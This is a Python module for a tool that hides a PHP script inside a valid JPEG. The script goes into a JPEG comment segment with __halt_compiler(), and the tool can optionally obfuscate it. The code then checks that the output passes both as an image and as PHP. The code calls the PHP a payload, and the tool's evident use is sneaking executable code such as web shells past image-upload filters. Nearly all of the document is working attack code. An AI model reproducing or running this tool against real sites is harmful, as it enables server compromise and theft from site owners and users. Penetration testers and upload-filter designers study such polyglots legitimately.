import struct
import os
import sys
import re
from pathlib import Path
import subprocess

from obfuscation_techniques import obfuscate_payload



valid_payload_extensions = ['.php']
valid_polyglot_types = ['comment-insertion']


# return the file extension in lowercase, including the dot (e.g., '.zip')
def get_extension(path: str) -> str:
	return os.path.splitext(path)[1].lower()




# Analyzes the binary structure of a JPEG file by jumping through its markers to ensure that no segment is truncated or misaligned.
def is_valid_jpg(file_path: str, verbose: bool = False) -> bool:

    if not os.path.isfile(file_path):
        if verbose: print(f"[ERROR]: {file_path} not found.")
        return False
        
    with open(file_path, 'rb') as f:
        data = f.read()
        
    file_len = len(data)
    
    # 1. Check Start of Image (SOI) signature
    if file_len < 2 or data[:2] != b'\xff\xd8':
        if verbose: print("[ERROR]: Start of Image (SOI) failure. Not a JPEG.")
        return False
        
    offset = 2
    
    # 2. Parse structural segments
    while offset < file_len:
		# JPEG markers always start with 0xFF.
		# There may be 0xFF padding bytes; we skip them.
        while offset < file_len and data[offset] == 0xFF:
            offset += 1
            
        if offset >= file_len:
            break
            
        marker = data[offset]
        offset += 1
        
        # End of Image (EOI) -> 0xD9. This means that the file is complete and healthy.
        if marker == 0xD9:
            if verbose: print("[+] EOI marker (FF D9) located. Structure intact.")
            return True
            
        # Start of Scan (SOS) -> 0xDA. Aquí empiezan los datos comprimidos de la imagen real.
        if marker == 0xDA:
            if verbose: print("  [*] SOS marker (FF DA) reached. Verifying final EOI...")
            # Entropy data does not have a length field.
			# Simply verify that the file ends correctly later.
            if b'\xff\xd9' in data[offset:]:
                if verbose: print("[+] Valid JPG ready to render.")
                return True
            else:
                if verbose: print("[ERROR]: Truncated file: EOI not found after image data.")
                return False
                
        # For any other segment (APPn, COM, DHT, DQT), we read its length.
        if offset + 2 > file_len:
            if verbose: print("File prematurely truncated while reading headers.")
            return False
            
        # Extract length (2 bytes, Big Endian)
        length = struct.unpack('>H', data[offset:offset+2])[0]
        
        if length < 2:
            if verbose: print(f"[-] Corrupt length ({length} bytes) in FF {hex(marker)[2:].upper()} marker.")
            return False
            
        if verbose:
            print(f"  [*]  FF {hex(marker)[2:].upper()} marker: {length} bytes")
            
        # Jump to the start of the next scoreboard
        offset += length
        
    if verbose: print("[WARNING]: Invalid structure. The EOF was reached without reading the final scoreboard.")
    return False






def structural_validation(output_file_path: str, payload_extension: str, verbose: bool = False):

	if not os.path.isfile(output_file_path):
		print(f"[ERROR]: Output file {output_file_path} not found.")
		return False

	if verbose:
		print(f"Starting structural validation for {output_file_path} with payload type {payload_extension} ...")

	if is_valid_jpg(output_file_path, verbose):
		print("Structural validation passed for JPG file.")
	else:
		print("[WARNING]: Structural validation failed for JPG file.")
		return False


	if payload_extension == '.php':
		try:
			resultado = subprocess.run(
				["php", "-l", output_file_path],
				stdout=subprocess.PIPE,
				stderr=subprocess.PIPE
			)
			
			if resultado.returncode != 0:
				print("[WARNING]: Structural validation failed for PHP script.")
				return False
			elif verbose:
				print("Structural validation passed for PHP script.")
				return True
			else:
				return True
		except FileNotFoundError:
			print("[WARNING]: 'php' not found. Is the php utility installed and added to PATH?")
			return False
		except Exception as e:
			print(f"[WARNING]: Error during PHP validation: {e}")
			return False
	else:
		print(f'[WARNING]: payload extension {payload_extension} not recognized.')
		return False

		
			



def structural_ensambling_php_comment_insertion(jpg_file_path: str, php_file_path: str, output_file_path: str, verbose: bool = False, obfuscate: bool = False):


	jpeg_data = Path(jpg_file_path).read_bytes()

	if jpeg_data[:2] != b'\xff\xd8':
		raise ValueError("[ERROR]: The file is not a valid JPG.")

	raw_php = Path(php_file_path).read_text(encoding="utf-8").strip()
	
	# 1. Remove declare(strict_types=1); because it breaks the Polyglot
	raw_php = re.sub(r'declare\s*\(\s*strict_types\s*=\s*[01]\s*\)\s*;', '', raw_php, flags=re.IGNORECASE)

	# 2. Remove closing tag if it exists
	if raw_php.endswith("?>"):
		raw_php = raw_php[:-2].strip()

	# 3. Add opening label only if it is not present
	if not raw_php.startswith("<?php"):
		raw_php = "<?php\n" + raw_php

	if obfuscate:
		raw_php = obfuscate_payload(raw_php, get_extension(php_file_path))
	else:
		raw_php = raw_php.encode("utf-8")
	
	# __halt_compiler() stops execution before reading the rest of the JPEG
	php_payload = raw_php + b"\n__halt_compiler();\n"

	segment_len = len(php_payload) + 2
	if segment_len > 65535:
		raise ValueError("[ERROR] The PHP script exceeds the JPEG segment limit (max. 65535 bytes).")

	com_segment = b'\xff\xfe' + struct.pack('>H', segment_len) + php_payload

	offset = 2 
	while offset < len(jpeg_data):
		marker = jpeg_data[offset:offset+2]
		
		# Skip metadata segments (APP0-APP15)
		if b'\xff\xe0' <= marker <= b'\xff\xef':
			seg_length = struct.unpack('>H', jpeg_data[offset+2:offset+4])[0]
			offset += 2 + seg_length
		else:
			break
			
	if verbose:
		print(f"[*] Injecting COM segment at offset {hex(offset)}")

	polyglot_data = jpeg_data[:offset] + com_segment + jpeg_data[offset:]

	Path(output_file_path).write_bytes(polyglot_data)
	
	if verbose:
		print(f"[+] Polyglot successfully generated: {output_file_path}")




def format_parsing(carrier_file_path: str, payload_file_path: str, polyglot_type: str, verbose: bool = False):
	polyglot_type = polyglot_type.lower()
		
	if get_extension(carrier_file_path) != '.jpg':
		print("[ERROR]: Invalid JPG image type. The input file must have a .jpg extension.")
		return False
	elif get_extension(payload_file_path) not in valid_payload_extensions:
		print("[ERROR]: Invalid payload file type. Must be a PHP script.")
		return False
	elif polyglot_type not in valid_polyglot_types and polyglot_type != 'original':
		print(f"[ERROR]: Invalid polyglot type. Must be one of the following: {', '.join(valid_polyglot_types)}.")
		return False
	elif not is_valid_jpg(carrier_file_path):
		print("[ERROR]: The JPG file is not valid or is corrupted.")
		return False

	else:
		if verbose:
			print(f"[*] Format parsing successful. PHP: {carrier_file_path}, Payload: {payload_file_path}, Polyglot type: {polyglot_type}")
		return True







def merge_jpg(php_file_path: str, payload_file_path: str, output_file_path: str, polyglot_type: str, verbose: bool = False, obfuscate: bool = False):
	if not format_parsing(php_file_path, payload_file_path, polyglot_type, verbose):
		sys.exit(1)

	match polyglot_type:
		case 'comment-insertion':
			structural_ensambling_php_comment_insertion(php_file_path, payload_file_path, output_file_path, verbose, obfuscate)
		case _:
			print(f"[ERROR]: Invalid polyglot type: {polyglot_type}. Must be one of: {', '.join(valid_polyglot_types)}.")
			sys.exit(1)


	if structural_validation(output_file_path, get_extension(payload_file_path), verbose):
	
		print(f"{output_file_path} is a valid polyglot JPG/{get_extension(payload_file_path)[1:]} file.\n")
	else:
		print(f"[WARNING]: {output_file_path} is a polyglot JPG/{get_extension(payload_file_path)[1:]} file but failed structural validation. It may not work correctly in all viewers or environments.\n")
	